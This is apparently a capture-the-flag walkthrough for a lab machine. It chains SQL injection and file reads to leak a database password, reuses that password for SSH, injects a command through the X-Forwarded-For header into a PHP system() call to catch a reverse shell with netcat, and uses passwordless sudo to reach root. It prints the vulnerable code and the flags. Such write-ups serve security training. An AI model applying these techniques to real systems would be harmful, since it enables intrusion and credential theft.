
<img width="1230" height="521" alt="immagine" src="https://github.com/user-attachments/assets/2500e856-1454-477e-ac3a-c2afb32ac76a" />

<img width="1223" height="723" alt="immagine" src="https://github.com/user-attachments/assets/30bf6e48-59b5-46a1-96e1-395c238a89fa" />

<img width="1225" height="695" alt="immagine" src="https://github.com/user-attachments/assets/e623a35b-943f-4130-b76e-7ab06a72bfc4" />

<img width="1226" height="657" alt="immagine" src="https://github.com/user-attachments/assets/a6325571-dbcc-4d7b-8e81-4642e72935a0" />

<img width="1229" height="655" alt="immagine" src="https://github.com/user-attachments/assets/e74f0fb4-eb5d-460c-9c43-5522ff517524" />

insert in challenge.php

<img width="1401" height="447" alt="immagine" src="https://github.com/user-attachments/assets/e18a04e6-ba70-439d-882c-bc5bb1966206" />

use group_concat() to get records instead of only one

<img width="1221" height="779" alt="immagine" src="https://github.com/user-attachments/assets/78a13243-bb36-4ca8-b64f-fd49820d16a9" />

all databases

<img width="1226" height="655" alt="immagine" src="https://github.com/user-attachments/assets/9162c33f-bde7-4582-82ff-6411ebfbed1b" />

We can try reading files, in this case /etc/passwd file

<img width="1225" height="649" alt="immagine" src="https://github.com/user-attachments/assets/f74ce83e-56c3-4cae-9395-5be7171797a4" />

Try index.php in /var/www/html

<img width="1227" height="652" alt="immagine" src="https://github.com/user-attachments/assets/d90acfc2-d80d-4511-903c-74189e383dcc" />

It uses config.php for the SQL connection, so we can try read that

<img width="1225" height="651" alt="immagine" src="https://github.com/user-attachments/assets/d433e571-698a-43c2-b96d-fdb0d06a4a9f" />

We got the credentials for the uhc user: uhc-11qual-global-pw, it's a global password, so we can try access from SSH with these credentials

```
$ ssh uhc@10.129.96.75
The authenticity of host '10.129.96.75 (10.129.96.75)' can't be established.
ED25519 key fingerprint is SHA256:hE6H4DrsHebfs+gclhz9SL77tMpy8aKR3vp8Y0NRDvY.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.96.75' (ED25519) to the list of known hosts.
uhc@10.129.96.75's password: 
Welcome to Ubuntu 20.04.3 LTS (GNU/Linux 5.4.0-77-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

0 updates can be applied immediately.


The list of available updates is more than a week old.
To check for new updates run: sudo apt update
Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.


Last login: Mon Nov  8 21:19:42 2021 from 10.10.14.8
uhc@union:~$
```
And we are in

```
uhc@union:~$ ls
user.txt
uhc@union:~$ cat user.txt
e95bffc0122e434ad180d7ebb11d147c
```

## Privilege Escalation
launching linpeas.sh we can see the target is vulnerable to CVE-2021-4034 (Polkit) but we can't use it as we can't compile the PoC and we can't run it.
So we can try and read the other files on /var/www/html.

firewall.php is useful as it says that our IP address is now unlocked for SSH, so we can think that some system commands run on that page.
```
uhc@union:~/10.10.15.94:8000/CVE-2021-4034$ cat /var/www/html/firewall.php
<?php
require('config.php');

if (!($_SESSION['Authenticated'])) {
  echo "Access Denied";
  exit;
}

?>
<link href="//maxcdn.bootstrapcdn.com/bootstrap/4.1.1/css/bootstrap.min.css" rel="stylesheet" id="bootstrap-css">
<script src="//maxcdn.bootstrapcdn.com/bootstrap/4.1.1/js/bootstrap.min.js"></script>
<script src="//cdnjs.cloudflare.com/ajax/libs/jquery/3.2.1/jquery.min.js"></script>
<!------ Include the above in your HEAD tag ---------->

<div class="container">
		<h1 class="text-center m-5">Join the UHC - November Qualifiers</h1>
		
	</div>
	<section class="bg-dark text-center p-5 mt-4">
		<div class="container p-5">
<?php
  if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
  } else {
    $ip = $_SERVER['REMOTE_ADDR'];
  };
  system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");
?>
              <h1 class="text-white">Welcome Back!</h1>
              <h3 class="text-white">Your IP Address has now been granted SSH Access.</h3>
		</div>
	</section>
</div>
```
As we can see the line ```system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");``` adds our IP to iptables. For the $_SERVER['REMOTE_ADDR'] we can't do nothing, but we can modify the HTTP_X_FORWARDED_FOR in a HTTP request. There is no output on the page that can show if our command worked so we can start a listener on our machine and check if some package comes to us.

(Remember to leave a blank line at the end of the request)

<img width="1221" height="658" alt="immagine" src="https://github.com/user-attachments/assets/a2bb7c76-0a74-4aba-adb4-c9c111cc5729" />

```
$ sudo tcpdump -ni tun0 icmp | grep 10.129.96.75
tcpdump: verbose output suppressed, use -v[v]... for full protocol decode
listening on tun0, link-type RAW (Raw IP), snapshot length 262144 bytes
12:56:54.412691 IP 10.129.96.75 > 10.10.15.94: ICMP echo request, id 1, seq 1, length 64
12:56:54.412719 IP 10.10.15.94 > 10.129.96.75: ICMP echo reply, id 1, seq 1, length 64
```

We can now try to get a reverse shell

<img width="613" height="662" alt="immagine" src="https://github.com/user-attachments/assets/69d6f98b-654b-4564-95fb-33b791255462" />

```
$ nc -lnvp 9001
Listening on 0.0.0.0 9001
Connection received on 10.129.96.75 50724
/bin/sh: 0: can't access tty; job control turned off
$ whoami
www-data
```
We can run sudo with no password

```
$ sudo -l
Matching Defaults entries for www-data on union:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on union:
    (ALL : ALL) NOPASSWD: ALL
$ sudo su
id
uid=0(root) gid=0(root) groups=0(root)
cat /root/root.txt
38ae5a5946bf5fbc63e3d5237c5b0693
```







